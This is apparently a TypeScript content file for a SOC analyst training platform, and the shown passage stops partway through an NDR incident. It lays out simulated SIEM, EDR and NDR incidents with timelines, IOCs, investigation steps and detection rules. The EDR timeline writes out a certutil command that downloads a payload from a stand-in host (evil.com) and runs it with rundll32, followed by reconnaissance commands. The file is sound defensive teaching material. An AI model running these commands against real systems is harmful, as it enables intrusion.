// SHADOWXLAB - SOC Tool Deep Content
// 5W1H framework, real incidents, guided workflows, framework alignment
// Learn → Do → Practise → Implement → Excel progression

import { SOCToolType } from './types';

// ============================================================================
// 5W1H DEFINITIONS PER TOOL
// ============================================================================
export interface Tool5W1H {
  what: string;
  why: string;
  who: string;
  when: string;
  where: string;
  how: string;
}

export interface RealIncident {
  id: string;
  title: string;
  severity: 'low' | 'medium' | 'high' | 'critical';
  category: string;
  mitreTactic: string;
  mitreId: string;
  description: string;
  timeline: { time: string; event: string; source: string }[];
  investigationSteps: { step: number; action: string; tool: string; expected: string; hint: string }[];
  iocs: { type: string; value: string; context: string }[];
  correctAction: string;
  wrongActions: string[];
  businessImpact: string;
  frameworks: string[];
  certAlignment: string[];
}

export interface ProgressionStage {
  level: 'learn' | 'do' | 'practise' | 'implement' | 'excel';
  label: string;
  description: string;
  tasks: string[];
  unlockCriteria: string;
}

export interface SOCToolContent {
  toolId: SOCToolType;
  fiveW1H: Tool5W1H;
  incidents: RealIncident[];
  progression: ProgressionStage[];
  frameworks: { name: string; controls: string[]; relevance: string }[];
  certifications: { name: string; examCode: string; domains: string[] }[];
  asciiVisual: string;
  keyMetrics: { name: string; value: string; target: string; status: 'good' | 'warning' | 'critical' }[];
  correlationRules: { name: string; logic: string; severity: string }[];
}

// ============================================================================
// SIEM CONTENT
// ============================================================================
const siemContent: SOCToolContent = {
  toolId: 'siem',
  fiveW1H: {
    what: 'Security Information and Event Management — centralized platform that ingests, normalizes, correlates, and alerts on security events from every log source in the enterprise. Think of it as the brain of the SOC: every firewall drop, every failed login, every DNS query flows here.',
    why: 'Without SIEM, a SOC analyst reviews logs from 15+ tools individually — impossible at scale. SIEM correlates "3 failed logins from Russia + VPN connection + PowerShell execution" into a single actionable offense. It reduces Mean Time to Detect (MTTD) from hours to minutes. Regulatory frameworks (ISO 27001 A.12.4, PCI DSS 10.6, CERT-In) mandate centralized log monitoring.',
    who: 'SOC L1 Analyst: triage offenses, verify true/false positives. SOC L2 Analyst: deep-dive investigations, write correlation rules. Incident Responder: timeline reconstruction, evidence collection. SOC Manager: dashboard reviews, SLA tracking, capacity planning. GRC Officer: compliance evidence, audit trail verification.',
    when: 'Real-time: Alert fires → L1 triages within 15 min SLA. Scheduled: Daily offense review, weekly trend analysis, monthly compliance reporting. Reactive: Post-incident forensic timeline reconstruction. Proactive: Threat hunting using historical log queries.',
    where: 'On-premises SIEM appliance or cloud-hosted. Receives logs from: Domain Controllers (Event IDs 4624-4634), Firewalls (deny/allow), Proxy (URL categories), EDR (process telemetry), VPN (connection logs), DNS (query logs), Email Gateway (attachment scanning), Cloud (AWS CloudTrail, Azure Activity).',
    how: 'Log Collection (agents/syslog/API) → Parsing & Normalization (field mapping) → Enrichment (GeoIP, threat intel, asset context) → Correlation (rule-based + behavioral) → Offense Creation (grouped alerts) → Analyst Triage (investigate + decide) → Response (contain/escalate/close) → Reporting (metrics/compliance).'
  },
  incidents: [
    {
      id: 'SIEM-INC-001',
      title: 'Brute Force → Credential Stuffing → Lateral Movement',
      severity: 'critical',
      category: 'Credential Attack',
      mitreTactic: 'Credential Access → Lateral Movement',
      mitreId: 'T1110.001 → T1021.002',
      description: 'Multiple failed login attempts from external IPs targeting VPN gateway, followed by successful authentication and immediate RDP connections to internal servers.',
      timeline: [
        { time: '08:15:23', event: '47 failed VPN logins from 185.220.101.x (Tor exit node)', source: 'VPN Gateway' },
        { time: '08:22:41', event: 'Successful VPN login: user "r.kumar" from 185.220.101.34', source: 'VPN Gateway' },
        { time: '08:23:05', event: 'RDP connection from VPN IP to DC01 (Domain Controller)', source: 'Windows Event 4624' },
        { time: '08:23:18', event: 'New admin group membership: r.kumar added to Domain Admins', source: 'Windows Event 4728' },
        { time: '08:24:01', event: 'PsExec execution on FILE-SRV-01, FILE-SRV-02', source: 'EDR Telemetry' },
        { time: '08:25:33', event: 'Large SMB transfer: 2.3GB to external IP', source: 'Firewall Logs' }
      ],
      investigationSteps: [
        { step: 1, action: 'Review offense details and source events', tool: 'SIEM Offense Queue', expected: 'Identify brute force pattern from Tor exit node', hint: 'Check source IP reputation and login failure count' },
        { step: 2, action: 'Pivot on successful login username', tool: 'SIEM Log Search', expected: 'Find r.kumar normal login patterns — this is anomalous', hint: 'Compare login times, source IPs, and geo-location with baseline' },
        { step: 3, action: 'Check post-authentication activity', tool: 'SIEM + EDR', expected: 'RDP to DC is highly suspicious for a regular user', hint: 'Normal users never RDP to Domain Controllers' },
        { step: 4, action: 'Verify privilege escalation', tool: 'SIEM Event ID 4728', expected: 'Domain Admin addition is a critical indicator', hint: 'Cross-reference with HR — was this an approved change?' },
        { step: 5, action: 'Assess data exfiltration scope', tool: 'NDR + Firewall', expected: 'Quantify data volume and destination', hint: 'Check if destination IP is known bad or cloud storage' },
        { step: 6, action: 'Contain and escalate', tool: 'SOAR Playbook', expected: 'Disable account, block IP, isolate endpoints', hint: 'Document timeline for IR report and CERT-In notification' }
      ],
      iocs: [
        { type: 'IP Address', value: '185.220.101.34', context: 'Tor exit node — used for VPN brute force' },
        { type: 'Username', value: 'r.kumar', context: 'Compromised credential — legitimate employee' },
        { type: 'Event ID', value: '4728', context: 'Privilege escalation — Domain Admin group modification' },
        { type: 'Tool', value: 'PsExec', context: 'Lateral movement — remote execution on file servers' },
        { type: 'Network', value: '2.3GB SMB outbound', context: 'Data exfiltration indicator' }
      ],
      correctAction: 'Immediately disable r.kumar account, block Tor exit node IP range at firewall, isolate affected endpoints (DC01, FILE-SRV-01, FILE-SRV-02), escalate to L2/IR team, initiate CERT-In 6-hour reporting timer.',
      wrongActions: [
        'Closing as false positive without investigating post-login activity',
        'Only blocking the single IP without checking for other Tor nodes',
        'Waiting for manager approval before containment (SLA breach risk)',
        'Not checking if r.kumar credentials were leaked in breach databases'
      ],
      businessImpact: 'Potential data breach of 2.3GB from file servers. If PII/financial data included: DPDP Act notification required within 72 hours, CERT-In within 6 hours. Estimated financial impact: ₹2-5 Crore (regulatory fines + remediation + reputation).',
      frameworks: ['NIST CSF DE.CM-1', 'ISO 27001 A.12.4.1', 'PCI DSS 10.6', 'MITRE ATT&CK T1110', 'CERT-In Mandatory Reporting', 'DPDP Act 2023 Section 8'],
      certAlignment: ['CompTIA Security+ SY0-701 Domain 4', 'CEH Module 6', 'SC-200 Module 3', 'CISSP Domain 7']
    },
    {
      id: 'SIEM-INC-002',
      title: 'Insider Threat — Unauthorized Data Access by Terminated Employee',
      severity: 'high',
      category: 'Insider Threat',
      mitreTactic: 'Collection → Exfiltration',
      mitreId: 'T1213 → T1567',
      description: 'Employee terminated 2 days ago still has active AD account. Accessed confidential HR records and uploaded to personal cloud storage.',
      timeline: [
        { time: '22:45:10', event: 'VPN login: user "p.sharma" from residential IP', source: 'VPN Gateway' },
        { time: '22:46:30', event: 'File access: \\\\HR-SRV\\Compensation\\2024-salary-structure.xlsx', source: 'Windows Event 4663' },
        { time: '22:47:15', event: 'File access: \\\\HR-SRV\\PII\\employee-aadhaar-records.csv', source: 'Windows Event 4663' },
        { time: '22:48:00', event: 'HTTPS POST to drive.google.com (15MB upload)', source: 'Proxy Logs' },
        { time: '22:48:45', event: 'DLP alert: PII pattern detected in outbound transfer', source: 'DLP Engine' }
      ],
      investigationSteps: [
        { step: 1, action: 'Verify employee status with HR', tool: 'HR System / IAM', expected: 'Confirm termination date and offboarding status', hint: 'Check if offboarding ticket was raised and completed' },
        { step: 2, action: 'Review access patterns', tool: 'SIEM Log Search', expected: 'After-hours VPN + sensitive file access = high risk', hint: 'Compare with normal working hours and role-based access' },
        { step: 3, action: 'Analyze DLP alert details', tool: 'DLP Console', expected: 'PII data (Aadhaar numbers) detected in upload', hint: 'Under DPDP Act, Aadhaar is sensitive personal data' },
        { step: 4, action: 'Quantify data exposure', tool: 'File Audit Logs', expected: 'Determine exactly which files were accessed and exfiltrated', hint: 'Check file classification labels' },
        { step: 5, action: 'Immediate containment', tool: 'IAM + VPN', expected: 'Disable account, revoke VPN certificate, block IP', hint: 'Also check for any scheduled tasks or persistence mechanisms' }
      ],
      iocs: [
        { type: 'Username', value: 'p.sharma', context: 'Terminated employee with active credentials' },
        { type: 'File Path', value: '\\\\HR-SRV\\PII\\employee-aadhaar-records.csv', context: 'Sensitive PII data — Aadhaar numbers' },
        { type: 'Destination', value: 'drive.google.com', context: 'Personal cloud storage — data exfiltration channel' },
        { type: 'Time', value: '22:45 IST', context: 'After-hours access — outside normal business operations' }
      ],
      correctAction: 'Disable AD account immediately, revoke all access tokens and certificates, escalate to Legal and HR, preserve forensic evidence, initiate DPDP notification process for PII breach, file CERT-In report.',
      wrongActions: [
        'Treating DLP alert as false positive without checking employee status',
        'Only disabling VPN without revoking AD account and tokens',
        'Not involving Legal team for insider threat cases',
        'Deleting log evidence before forensic preservation'
      ],
      businessImpact: 'PII breach involving Aadhaar data of employees. DPDP Act 2023 requires Data Fiduciary notification to Board within 72 hours. Potential regulatory fine up to ₹250 Crore. HR and Legal must be engaged immediately.',
      frameworks: ['NIST CSF PR.AC-1', 'ISO 27001 A.9.2.6', 'DPDP Act Section 8', 'CERT-In Guidelines', 'MITRE ATT&CK T1213'],
      certAlignment: ['CompTIA Security+ SY0-701 Domain 5', 'CISSP Domain 2', 'SC-200 Module 5']
    },
    {
      id: 'SIEM-INC-003',
      title: 'Phishing Campaign — Malicious Macro Delivery',
      severity: 'high',
      category: 'Phishing',
      mitreTactic: 'Initial Access → Execution',
      mitreId: 'T1566.001 → T1059.001',
      description: 'Email gateway detected spear-phishing emails with weaponized Excel attachments targeting Finance department. One user opened the attachment.',
      timeline: [
        { time: '09:30:00', event: '12 emails from "invoice@techsecure-payments.com" to Finance team', source: 'Email Gateway' },
        { time: '09:31:15', event: 'Email attachment: "Q4-Invoice-Final.xlsm" (macro-enabled)', source: 'Email Gateway' },
        { time: '09:42:30', event: 'User "a.verma" opened attachment on WORKSTATION-023', source: 'EDR Telemetry' },
        { time: '09:42:35', event: 'EXCEL.EXE spawned powershell.exe with encoded command', source: 'EDR Process Tree' },
        { time: '09:42:40', event: 'DNS query to c2-update-service.xyz (newly registered domain)', source: 'DNS Logs' },
        { time: '09:43:00', event: 'HTTPS connection established to 45.33.32.156:443', source: 'Firewall Logs' }
      ],
      investigationSteps: [
        { step: 1, action: 'Analyze email headers and sender domain', tool: 'Email Gateway', expected: 'Domain "techsecure-payments.com" registered 2 days ago — typosquat', hint: 'Check WHOIS, compare with legitimate domain' },
        { step: 2, action: 'Identify all recipients', tool: 'SIEM + Email Logs', expected: '12 recipients in Finance — scope the blast radius', hint: 'Check who else opened the attachment' },
        { step: 3, action: 'Analyze process chain on infected host', tool: 'EDR Process Tree', expected: 'EXCEL → PowerShell → encoded command = malware delivery', hint: 'Excel should never spawn PowerShell' },
        { step: 4, action: 'Check C2 domain reputation', tool: 'Threat Intel Platform', expected: 'Newly registered domain, no reputation — likely malicious', hint: 'Run WHOIS, check domain age, SSL certificate' },
        { step: 5, action: 'Contain infected endpoint', tool: 'EDR + Network', expected: 'Isolate WORKSTATION-023, block C2 domain/IP', hint: 'Also block at DNS sinkhole level' },
        { step: 6, action: 'Quarantine emails for all recipients', tool: 'Email Gateway', expected: 'Remove unread copies from all 12 mailboxes', hint: 'Use admin purge — not just delete' }
      ],
      iocs: [
        { type: 'Domain', value: 'techsecure-payments.com', context: 'Typosquat — registered 2 days before campaign' },
        { type: 'File', value: 'Q4-Invoice-Final.xlsm', context: 'Macro-enabled Excel — malware dropper' },
        { type: 'Hash', value: 'SHA256: a7f3...9d2e', context: 'Malicious document hash' },
        { type: 'Domain', value: 'c2-update-service.xyz', context: 'Command and Control domain' },
        { type: 'IP', value: '45.33.32.156', context: 'C2 server IP address' },
        { type: 'Process', value: 'EXCEL.EXE → powershell.exe -enc', context: 'Malicious process chain' }
      ],
      correctAction: 'Isolate WORKSTATION-023 via EDR, block C2 domain and IP at firewall and DNS, quarantine emails from all 12 mailboxes, scan all Finance endpoints for IOCs, reset a.verma credentials, escalate to L2 for malware analysis.',
      wrongActions: [
        'Only blocking the sender email without checking all 12 recipients',
        'Deleting the email without preserving it as evidence',
        'Not isolating the endpoint while investigating',
        'Ignoring the C2 connection and only focusing on the email'
      ],
      businessImpact: 'Active C2 connection from Finance workstation. If ransomware payload deployed: potential encryption of financial data, business disruption. If data theft: PCI DSS breach notification required. Estimated impact: ₹50 Lakh - ₹2 Crore.',
      frameworks: ['NIST CSF DE.AE-2', 'ISO 27001 A.12.2.1', 'PCI DSS 5.1', 'MITRE ATT&CK T1566.001', 'CERT-In Advisory'],
      certAlignment: ['CompTIA Security+ SY0-701 Domain 2', 'CEH Module 9', 'SC-200 Module 2']
    }
  ],
  progression: [
    { level: 'learn', label: 'LEARN', description: 'Understand SIEM architecture, log flow, and correlation engine fundamentals', tasks: ['Read log source inventory and understand EPS capacity', 'Study correlation rule logic and offense creation', 'Review MITRE ATT&CK mapping for each rule', 'Understand SLA timers and escalation matrix'], unlockCriteria: 'Complete all reading tasks' },
    { level: 'do', label: 'DO', description: 'Follow guided investigation on pre-loaded offense', tasks: ['Open offense SIEM-INC-001 and follow step-by-step guide', 'Identify source events and correlate timeline', 'Map IOCs to threat intelligence feeds', 'Document findings in investigation notes'], unlockCriteria: 'Complete guided investigation with 80%+ accuracy' },
    { level: 'practise', label: 'PRACTISE', description: 'Investigate real incidents with partial guidance', tasks: ['Triage 3 offenses independently with hint system', 'Write your own correlation rule for a detection gap', 'Perform timeline reconstruction for multi-stage attack', 'Generate compliance evidence report'], unlockCriteria: 'Triage 3 offenses with correct disposition' },
    { level: 'implement', label: 'IMPLEMENT', description: 'Build detection logic and improve SOC processes', tasks: ['Create custom correlation rule for insider threat detection', 'Build dashboard for executive reporting', 'Design alert enrichment workflow', 'Implement automated triage playbook'], unlockCriteria: 'Deploy 1 working correlation rule' },
    { level: 'excel', label: 'EXCEL', description: 'Handle complex multi-vector attacks under pressure', tasks: ['Investigate APT-style multi-stage attack with time pressure', 'Manage 5+ simultaneous offenses with prioritization', 'Produce board-ready incident report', 'Mentor junior analyst through investigation'], unlockCriteria: 'Score 90%+ on capstone scenario' }
  ],
  frameworks: [
    { name: 'NIST CSF', controls: ['DE.CM-1 (Network Monitoring)', 'DE.AE-2 (Event Analysis)', 'DE.AE-3 (Event Correlation)', 'RS.AN-1 (Incident Investigation)'], relevance: 'SIEM directly implements Detect and Respond functions' },
    { name: 'ISO 27001', controls: ['A.12.4.1 (Event Logging)', 'A.12.4.3 (Admin/Operator Logs)', 'A.16.1.2 (Reporting Security Events)'], relevance: 'Mandatory control for audit evidence and incident detection' },
    { name: 'PCI DSS', controls: ['10.2 (Audit Trail)', '10.6 (Log Review)', '10.7 (Log Retention)'], relevance: 'Cardholder data environments require centralized log monitoring' },
    { name: 'MITRE ATT&CK', controls: ['All Tactics', 'Detection coverage mapping', 'Gap analysis'], relevance: 'SIEM rules map directly to ATT&CK techniques for coverage assessment' },
    { name: 'CERT-In', controls: ['Mandatory 6-hour reporting', 'Log retention requirements', 'Incident classification'], relevance: 'Indian regulatory requirement for all organizations' },
    { name: 'DPDP Act 2023', controls: ['Section 8 (Data Breach Notification)', 'Personal data processing logs'], relevance: 'SIEM provides evidence trail for data protection compliance' }
  ],
  certifications: [
    { name: 'CompTIA Security+', examCode: 'SY0-701', domains: ['Domain 4: Security Operations'] },
    { name: 'CEH', examCode: 'v12', domains: ['Module 19: Cloud Computing', 'Module 20: Cryptography'] },
    { name: 'SC-200', examCode: 'Microsoft Security Operations Analyst', domains: ['Module 3: Microsoft Sentinel'] },
    { name: 'CISSP', examCode: '(ISC)²', domains: ['Domain 7: Security Operations'] },
    { name: 'CySA+', examCode: 'CS0-003', domains: ['Domain 3: Security Operations & Monitoring'] }
  ],
  asciiVisual: `
┌─────────────────────────────────────────────────────────────┐
│                    SIEM ARCHITECTURE                         │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  ┌──────────┐  ┌──────────┐  ┌──────────┐  ┌──────────┐    │
│  │ Firewall │  │  Windows  │  │   EDR    │  │  Cloud   │    │
│  │   Logs   │  │  Events   │  │Telemetry │  │  Trail   │    │
│  └────┬─────┘  └────┬─────┘  └────┬─────┘  └────┬─────┘    │
│       │              │              │              │          │
│       └──────────┬───┴──────────┬───┘              │          │
│                  ▼              ▼                   │          │
│         ┌────────────────────────────┐              │          │
│         │   LOG COLLECTOR / PARSER   │◄─────────────┘          │
│         │   Normalize → Enrich       │                         │
│         └────────────┬───────────────┘                         │
│                      ▼                                         │
│         ┌────────────────────────────┐                         │
│         │   CORRELATION ENGINE       │                         │
│         │   Rules + Behavioral       │                         │
│         └────────────┬───────────────┘                         │
│                      ▼                                         │
│         ┌────────────────────────────┐                         │
│         │   OFFENSE QUEUE            │                         │
│         │   ● Critical: 2            │                         │
│         │   ● High: 5                │                         │
│         │   ● Medium: 18             │                         │
│         └────────────┬───────────────┘                         │
│                      ▼                                         │
│         ┌────────────────────────────┐                         │
│         │   ANALYST TRIAGE           │                         │
│         │   Investigate → Decide     │                         │
│         │   → Contain → Report       │                         │
│         └────────────────────────────┘                         │
└─────────────────────────────────────────────────────────────┘`,
  keyMetrics: [
    { name: 'Events Per Second', value: '5,230', target: '< 10,000', status: 'good' },
    { name: 'MTTD', value: '8 min', target: '< 15 min', status: 'good' },
    { name: 'MTTR', value: '23 min', target: '< 30 min', status: 'good' },
    { name: 'SLA Compliance', value: '98.2%', target: '> 95%', status: 'good' },
    { name: 'False Positive Rate', value: '22%', target: '< 15%', status: 'warning' },
    { name: 'Detection Coverage', value: '67%', target: '> 80%', status: 'critical' }
  ],
  correlationRules: [
    { name: 'Brute Force Detection', logic: 'IF login_failures >= 5 FROM same_source WITHIN 5min THEN alert HIGH', severity: 'high' },
    { name: 'PowerShell Abuse', logic: 'IF process = powershell.exe AND args CONTAINS -enc THEN alert CRITICAL', severity: 'critical' },
    { name: 'Lateral Movement', logic: 'IF protocol IN (SMB,RDP) AND unique_destinations >= 3 WITHIN 10min THEN alert CRITICAL', severity: 'critical' },
    { name: 'Data Exfiltration', logic: 'IF bytes_out >= 50MB AND destination = external WITHIN 1hr THEN alert HIGH', severity: 'high' },
    { name: 'C2 Beacon', logic: 'IF outbound_periodic AND dest_reputation < 50 AND interval_consistent THEN alert CRITICAL', severity: 'critical' },
    { name: 'After-Hours Access', logic: 'IF login_success AND time NOT IN business_hours AND resource = critical THEN alert MEDIUM', severity: 'medium' }
  ]
};

// ============================================================================
// EDR CONTENT
// ============================================================================
const edrContent: SOCToolContent = {
  toolId: 'edr',
  fiveW1H: {
    what: 'Endpoint Detection and Response — agent-based platform deployed on every workstation and server that monitors process execution, file system changes, registry modifications, network connections, and user activity in real-time. Provides containment capability to isolate compromised endpoints remotely.',
    why: 'Firewalls see network traffic. SIEM sees logs. But EDR sees what happens ON the machine: which process spawned which child, what files were modified, what registry keys were changed. When malware executes, EDR captures the entire execution chain. Without EDR, you are blind to 60% of attack activity that occurs at the endpoint level.',
    who: 'SOC L1: Review EDR alerts, verify process trees, initial triage. SOC L2: Deep-dive process analysis, memory forensics, threat hunting. Incident Responder: Endpoint isolation, evidence collection, malware analysis. SOC Manager: Coverage metrics, agent health monitoring.',
    when: 'Continuous: Agents report telemetry every 1-5 seconds. Alert-driven: Suspicious process detected → immediate notification. Threat Hunting: Proactive queries across all endpoints for IOCs. Post-Incident: Historical process tree reconstruction.',
    where: 'Agent installed on: Windows workstations (all employees), Windows servers (DCs, file servers, app servers), Linux servers (web, database), MacOS devices (if applicable). Console: Cloud-hosted management portal. Integration: SIEM receives EDR alerts as log source.',
    how: 'Agent Installation → Continuous Telemetry Collection → Behavioral Analysis Engine → ML-based Anomaly Detection → Alert Generation → Process Tree Visualization → Analyst Investigation → Containment Action (isolate/kill/quarantine) → Remediation → Evidence Export.'
  },
  incidents: [
    {
      id: 'EDR-INC-001',
      title: 'Living-off-the-Land — LOLBins Fileless Attack',
      severity: 'critical',
      category: 'Fileless Malware',
      mitreTactic: 'Execution → Defense Evasion',
      mitreId: 'T1059.001 → T1218.011',
      description: 'Attacker using legitimate Windows binaries (certutil, mshta, rundll32) to download and execute malicious payloads without dropping files to disk. Traditional antivirus missed this completely.',
      timeline: [
        { time: '14:20:15', event: 'certutil.exe -urlcache -split -f http://evil.com/payload.dll C:\\Temp\\update.dll', source: 'EDR Process Monitor' },
        { time: '14:20:18', event: 'rundll32.exe C:\\Temp\\update.dll,DllMain', source: 'EDR Process Monitor' },
        { time: '14:20:22', event: 'rundll32.exe spawned cmd.exe with SYSTEM privileges', source: 'EDR Privilege Monitor' },
        { time: '14:20:25', event: 'cmd.exe executing: whoami /all, net user, net group "Domain Admins"', source: 'EDR Command Line' },
        { time: '14:21:00', event: 'Scheduled task created: "WindowsUpdate" pointing to malicious DLL', source: 'EDR Persistence Monitor' },
        { time: '14:22:30', event: 'WMI lateral movement to WORKSTATION-045, WORKSTATION-067', source: 'EDR Network Monitor' }
      ],
      investigationSteps: [
        { step: 1, action: 'Review process tree on infected endpoint', tool: 'EDR Process Explorer', expected: 'certutil downloading file is abnormal — legitimate use is for certificate management', hint: 'certutil -urlcache is a well-known LOLBin technique' },
        { step: 2, action: 'Analyze the downloaded DLL', tool: 'EDR File Analysis', expected: 'Check hash against threat intel, analyze exports', hint: 'DllMain export is suspicious — legitimate DLLs have specific entry points' },
        { step: 3, action: 'Check privilege escalation', tool: 'EDR Privilege Logs', expected: 'rundll32 running as SYSTEM = privilege escalation achieved', hint: 'How did user-level process gain SYSTEM? Check for exploit or token manipulation' },
        { step: 4, action: 'Map reconnaissance commands', tool: 'EDR Command History', expected: 'Discovery phase: whoami, net user, net group = attacker mapping the environment', hint: 'This is MITRE T1087 Account Discovery' },
        { step: 5, action: 'Check persistence mechanism', tool: 'EDR Scheduled Tasks', expected: 'Malicious scheduled task ensures survival after reboot', hint: 'Check all scheduled tasks created in last 24 hours' },
        { step: 6, action: 'Contain and remediate', tool: 'EDR Console', expected: 'Isolate all 3 endpoints, kill malicious processes, remove persistence', hint: 'Isolate FIRST, then investigate — prevent further spread' }
      ],
      iocs: [
        { type: 'Process', value: 'certutil.exe -urlcache', context: 'LOLBin — downloading payload using legitimate binary' },
        { type: 'File', value: 'C:\\Temp\\update.dll', context: 'Malicious DLL disguised as update' },
        { type: 'URL', value: 'http://evil.com/payload.dll', context: 'Payload delivery URL' },
        { type: 'Process', value: 'rundll32.exe → cmd.exe (SYSTEM)', context: 'Privilege escalation chain' },
        { type: 'Persistence', value: 'Scheduled Task: WindowsUpdate', context: 'Persistence mechanism — fake Windows Update' }
      ],
      correctAction: 'Isolate all 3 affected endpoints via EDR, kill malicious processes, remove scheduled task persistence, block payload URL at proxy, scan all endpoints for certutil download activity in last 7 days, escalate to IR team.',
      wrongActions: [
        'Running antivirus scan only — fileless attacks evade signature-based detection',
        'Deleting the DLL without analyzing it first — lose forensic evidence',
        'Not checking for lateral movement to other endpoints',
        'Only remediating one endpoint while attacker is on three'
      ],
      businessImpact: 'Attacker has SYSTEM-level access on 3 endpoints with persistence. WMI lateral movement indicates enterprise-wide compromise risk. Immediate containment required to prevent domain compromise.',
      frameworks: ['NIST CSF DE.CM-4', 'ISO 27001 A.12.2.1', 'MITRE ATT&CK T1059.001', 'CIS Control 10'],
      certAlignment: ['CompTIA Security+ Domain 4', 'CEH Module 7', 'SC-200 Module 2', 'CySA+ Domain 3']
    }
  ],
  progression: [
    { level: 'learn', label: 'LEARN', description: 'Understand endpoint telemetry, process trees, and behavioral analysis', tasks: ['Study Windows process hierarchy (normal vs suspicious)', 'Learn LOLBin techniques and detection', 'Understand EDR agent architecture', 'Review common MITRE execution techniques'], unlockCriteria: 'Complete reading tasks' },
    { level: 'do', label: 'DO', description: 'Follow guided process tree investigation', tasks: ['Analyze pre-loaded malicious process chain', 'Identify parent-child process anomalies', 'Map attack to MITRE ATT&CK', 'Practice endpoint isolation workflow'], unlockCriteria: 'Complete guided investigation' },
    { level: 'practise', label: 'PRACTISE', description: 'Investigate endpoint alerts independently', tasks: ['Triage 3 EDR alerts with partial guidance', 'Perform process tree analysis', 'Identify persistence mechanisms', 'Write containment recommendation'], unlockCriteria: 'Correctly identify 3 attack techniques' },
    { level: 'implement', label: 'IMPLEMENT', description: 'Create detection rules and response playbooks', tasks: ['Write custom detection rule for LOLBin abuse', 'Design endpoint containment playbook', 'Build threat hunting query for fileless attacks', 'Create alert enrichment workflow'], unlockCriteria: 'Deploy 1 custom detection rule' },
    { level: 'excel', label: 'EXCEL', description: 'Handle advanced endpoint compromises under pressure', tasks: ['Investigate multi-endpoint ransomware with time pressure', 'Perform live memory analysis', 'Coordinate containment across 10+ endpoints', 'Produce forensic evidence package'], unlockCriteria: 'Score 90%+ on advanced scenario' }
  ],
  frameworks: [
    { name: 'NIST CSF', controls: ['DE.CM-4 (Malicious Code Detection)', 'PR.DS-5 (Data Leak Protection)'], relevance: 'EDR implements Detect function at endpoint level' },
    { name: 'ISO 27001', controls: ['A.12.2.1 (Malware Protection)', 'A.12.6.1 (Vulnerability Management)'], relevance: 'Endpoint protection is mandatory control' },
    { name: 'MITRE ATT&CK', controls: ['Execution Tactics', 'Persistence Tactics', 'Defense Evasion'], relevance: 'EDR detects techniques across multiple attack phases' },
    { name: 'CIS Controls', controls: ['Control 10 (Malware Defenses)', 'Control 8 (Audit Log Management)'], relevance: 'EDR provides endpoint audit trail' }
  ],
  certifications: [
    { name: 'CompTIA Security+', examCode: 'SY0-701', domains: ['Domain 4: Security Operations'] },
    { name: 'CEH', examCode: 'v12', domains: ['Module 7: Malware Threats'] },
    { name: 'SC-200', examCode: 'Microsoft Security Operations Analyst', domains: ['Module 2: Defender for Endpoint'] },
    { name: 'CySA+', examCode: 'CS0-003', domains: ['Domain 4: Incident Response'] }
  ],
  asciiVisual: `
┌─────────────────────────────────────────────────────┐
│              EDR PROCESS TREE                        │
├─────────────────────────────────────────────────────┤
│                                                      │
│  explorer.exe (PID: 1234)                           │
│  └── outlook.exe (PID: 2345)                        │
│      └── EXCEL.EXE (PID: 3456)                      │
│          └── ⚠ powershell.exe (PID: 4567)           │
│              ├── cmd.exe (PID: 5678)                │
│              │   └── whoami.exe                      │
│              │   └── net.exe user /domain            │
│              └── ⚠ certutil.exe (PID: 6789)         │
│                  └── [DOWNLOAD] payload.dll          │
│                      └── ⚠ rundll32.exe             │
│                          └── cmd.exe [SYSTEM]        │
│                                                      │
│  ⚠ = Suspicious     🔴 = Malicious                  │
│  Normal: explorer → office apps                      │
│  Abnormal: office → powershell → certutil            │
└─────────────────────────────────────────────────────┘`,
  keyMetrics: [
    { name: 'Agent Coverage', value: '97.3%', target: '> 99%', status: 'warning' },
    { name: 'Detection Rate', value: '94.1%', target: '> 95%', status: 'warning' },
    { name: 'Avg Response Time', value: '4.2 min', target: '< 5 min', status: 'good' },
    { name: 'Endpoints Online', value: '2,431', target: '2,500', status: 'good' },
    { name: 'Quarantined Files', value: '23', target: 'N/A', status: 'good' },
    { name: 'Active Investigations', value: '7', target: 'N/A', status: 'warning' }
  ],
  correlationRules: [
    { name: 'LOLBin Execution', logic: 'IF process IN (certutil,mshta,rundll32,regsvr32) AND parent NOT IN expected THEN alert HIGH', severity: 'high' },
    { name: 'Process Injection', logic: 'IF process creates remote thread in another process THEN alert CRITICAL', severity: 'critical' },
    { name: 'Privilege Escalation', logic: 'IF user-level process spawns SYSTEM-level child THEN alert CRITICAL', severity: 'critical' },
    { name: 'Persistence Creation', logic: 'IF new scheduled_task OR new service OR new registry_run_key THEN alert MEDIUM', severity: 'medium' }
  ]
};

// ============================================================================
// NDR CONTENT
// ============================================================================
const ndrContent: SOCToolContent = {
  toolId: 'ndr',
  fiveW1H: {
    what: 'Network Detection and Response — passive and active monitoring of all network traffic, analyzing protocols, detecting anomalies in traffic patterns, identifying C2 communications, lateral movement, and data exfiltration attempts by establishing behavioral baselines and detecting deviations.',
    why: 'EDR sees endpoints. SIEM sees logs. NDR sees the NETWORK — the space between systems where attackers must traverse. When an attacker moves from compromised workstation to domain controller, NDR detects the abnormal RDP/SMB pattern. When malware beacons to C2, NDR identifies the periodic connection pattern. NDR catches what endpoint agents miss.',
    who: 'SOC L1: Review NDR alerts for suspicious traffic patterns. SOC L2: Deep packet analysis, protocol anomaly investigation. Threat Hunter: Proactive network-based threat hunting. Network Security Engineer: Baseline tuning, sensor placement.',
    when: 'Continuous: Real-time traffic monitoring 24/7. Alert-driven: Anomalous traffic detected → analyst notification. Baseline: Weekly pattern analysis and threshold adjustment. Forensic: Post-incident network traffic reconstruction.',
    where: 'Sensors deployed at: Network perimeter (DMZ tap), Internal network segments (core switch SPAN ports), Cloud VPC flow logs, East-West traffic monitoring between segments, Encrypted traffic analysis (TLS metadata).',
    how: 'Traffic Capture (SPAN/TAP/Flow) → Protocol Dissection → Behavioral Baseline → Anomaly Detection (ML + rules) → Alert Generation → Traffic Replay → Analyst Investigation → Network Containment (block/sinkhole) → Report.'
  },
  incidents: [
    {
      id: 'NDR-INC-001',
      title: 'DNS Tunneling — Data Exfiltration via DNS Queries',
      severity: 'critical',
      category: 'Data Exfiltration',
      mitreTactic: 'Exfiltration → Command and Control',
      mitreId: 'T1048.003 → T1071.004',
      description: 'Compromised endpoint encoding stolen data into DNS TXT record queries to attacker-controlled domain. Firewall allows DNS traffic, making this exfiltration channel invisible to traditional controls.',
      timeline: [
        { time: '11:00:00', event: 'NDR baseline deviation: DNS queries from WORKSTATION-089 increased 400%', source: 'NDR Behavioral Engine' },
        { time: '11:00:15', event: 'DNS query pattern: [base64].data-sync-service.xyz (TXT record)', source: 'NDR DNS Analysis' },
